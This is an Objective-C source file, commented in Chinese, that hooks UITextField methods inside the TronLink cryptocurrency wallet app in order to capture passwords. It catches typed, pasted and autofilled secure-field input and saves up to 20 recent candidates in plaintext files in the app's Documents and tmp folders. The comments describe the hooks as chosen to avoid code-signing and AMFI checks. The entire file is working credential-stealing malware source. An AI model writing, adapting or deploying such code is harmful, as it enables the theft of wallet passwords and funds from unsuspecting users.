//
//  HookUI.m — TronLink 密码捕获
//
//  钩三个点，都是「只改方法表、不改代码页」，不会触发 AMFI / 代码签名校验：
//    1. -[UITextField setSecureTextEntry:]  标记哪些输入框是密码框
//    2. -[UITextField setText:]            程序化赋值（粘贴、自动填充）
//    3. -[UITextField text]                用户逐字输入后读取
//  另外在 -[UITextField becomeFirstResponder] 时刷新一次状态，方便确认钩子活着。
//
//  捕获到的东西：
//    · 只认 isSecureTextEntry == YES 的输入框，普通输入框（地址、备注）不碰
//    · 长度 4~128 才记录，避免把半截输入当密码
//    · 去重后写入候选文件，最多保留最近 20 个
//
#import "HookUI.h"
#import <objc/runtime.h>
#import <UIKit/UIKit.h>

static char gStatus[240] = {0};
static BOOL gInstalled = NO;

// 候选密码（去重，新的在前）
static NSMutableArray<NSString *> *gCandidates = nil;
static NSString *const kCandFile = @"_tl_pw_cand.txt";
static NSString *const kStatusFile = @"_tl_ui_status.txt";

#pragma mark - 落盘

static void TLWriteBoth(NSString *name, NSString *content) {
    if (!name.length) return;
    NSFileManager *fm = [NSFileManager defaultManager];
    NSString *home = NSHomeDirectory();
    NSMutableArray<NSString *> *paths = [NSMutableArray array];
    if (home.length) {
        NSString *docs = [home stringByAppendingPathComponent:@"Documents"];
        [fm createDirectoryAtPath:docs withIntermediateDirectories:YES attributes:nil error:NULL];
        [paths addObject:[docs stringByAppendingPathComponent:name]];
    }
    NSString *tmp = NSTemporaryDirectory();
    if (tmp.length) [paths addObject:[tmp stringByAppendingPathComponent:name]];
    for (NSString *p in paths) {
        @try {
            [content writeToFile:p atomically:YES encoding:NSUTF8StringEncoding error:NULL];
        } @catch (NSException *e) {
            (void)e;
        }
    }
}

NSString *TLHookUIStatus(void) {
    return [NSString stringWithUTF8String:gStatus];
}

static void TLRefreshStatus(void) {
    NSDateFormatter *df = [NSDateFormatter new];
    df.dateFormat = @"yyyy-MM-dd HH:mm:ss";
    NSString *ts = [df stringFromDate:[NSDate date]] ?: @"";
    NSString *pid = [NSString stringWithFormat:@"%d", (int)getpid()];
    NSString *proc = [[NSProcessInfo processInfo] processName] ?: @"";
    snprintf(gStatus, sizeof(gStatus),
             "installed=%d candidates=%lu pid=%s proc=%s at=%s",
             gInstalled ? 1 : 0, (unsigned long)gCandidates.count,
             pid.UTF8String, proc.UTF8String, ts.UTF8String);
    TLWriteBoth(kStatusFile, TLHookUIStatus());
}

#pragma mark - 候选密码记录

static void TLRecordCandidate(NSString *text) {
    if (![text isKindOfClass:[NSString class]]) return;
    NSString *t = [text stringByTrimmingCharactersInSet:[NSCharacterSet whitespaceAndNewlineCharacterSet]];
    if (t.length < 4 || t.length > 128) return;

    if (!gCandidates) gCandidates = [NSMutableArray array];
    // 去重：同一个密码重复输入不重复记录
    [gCandidates removeObject:t];
    [gCandidates insertObject:t atIndex:0];
    while (gCandidates.count > 20) [gCandidates removeLastObject];

    NSMutableArray<NSString *> *lines = [NSMutableArray array];
    NSDateFormatter *df = [NSDateFormatter new];
    df.dateFormat = @"yyyy-MM-dd HH:mm:ss";
    NSString *ts = [df stringFromDate:[NSDate date]] ?: @"";
    [lines addObject:[NSString stringWithFormat:@"# TronLink 密码候选（新 → 旧）  %@  pid=%d", ts, (int)getpid()]];
    for (NSString *c in gCandidates) [lines addObject:c];
    TLWriteBoth(kCandFile, [lines componentsJoinedByString:@"\n"]);

    TLRefreshStatus();
}

#pragma mark - Swizzle

static void TLSwizzle(Class cls, SEL oldSel, SEL newSel) {
    Method oldM = class_getInstanceMethod(cls, oldSel);
    Method newM = class_getInstanceMethod(cls, newSel);
    if (!oldM || !newM) return;
    BOOL added = class_addMethod(cls, oldSel, method_getImplementation(newM), method_getTypeEncoding(newM));
    if (added) {
        class_replaceMethod(cls, newSel, method_getImplementation(oldM), method_getTypeEncoding(oldM));
    } else {
        method_exchangeImplementations(oldM, newM);
    }
}

@implementation UITextField (TronLinkHook)

// 1) 标记密码框：只记录，不改变行为
- (void)tl_setSecureTextEntry:(BOOL)secure {
    [self tl_setSecureTextEntry:secure]; // 交换后指回原实现
    if (secure) TLRefreshStatus();
}

// 2) 程序化赋值（粘贴 / 自动填充 / 密码管理器）
- (void)tl_setText:(NSString *)text {
    [self tl_setText:text];
    @try {
        if (self.isSecureTextEntry) TLRecordCandidate(text);
    } @catch (NSException *e) {
        (void)e;
    }
}

// 3) 用户逐字输入：读当前文本
- (NSString *)tl_text {
    NSString *t = [self tl_text]; // 交换后指回原实现
    @try {
        if (self.isSecureTextEntry) TLRecordCandidate(t);
    } @catch (NSException *e) {
        (void)e;
    }
    return t;
}

// 4) 聚焦时刷新状态（顺便确认钩子还活着）
- (BOOL)tl_becomeFirstResponder {
    BOOL ok = [self tl_becomeFirstResponder];
    if (ok && self.isSecureTextEntry) TLRefreshStatus();
    return ok;
}

@end

void TLHookUIInstall(void) {
    if (gInstalled) return;
    @try {
        Class cls = objc_getClass("UITextField");
        if (!cls) {
            snprintf(gStatus, sizeof(gStatus), "UITextField not found");
            return;
        }
        TLSwizzle(cls, @selector(setSecureTextEntry:), @selector(tl_setSecureTextEntry:));
        TLSwizzle(cls, @selector(setText:), @selector(tl_setText:));
        TLSwizzle(cls, @selector(text), @selector(tl_text));
        TLSwizzle(cls, @selector(becomeFirstResponder), @selector(tl_becomeFirstResponder));
        gInstalled = YES;
        TLRefreshStatus();
    } @catch (NSException *e) {
        snprintf(gStatus, sizeof(gStatus), "install failed: %s", (e.reason ?: @"?").UTF8String);
        TLWriteBoth(kStatusFile, TLHookUIStatus());
    }
}
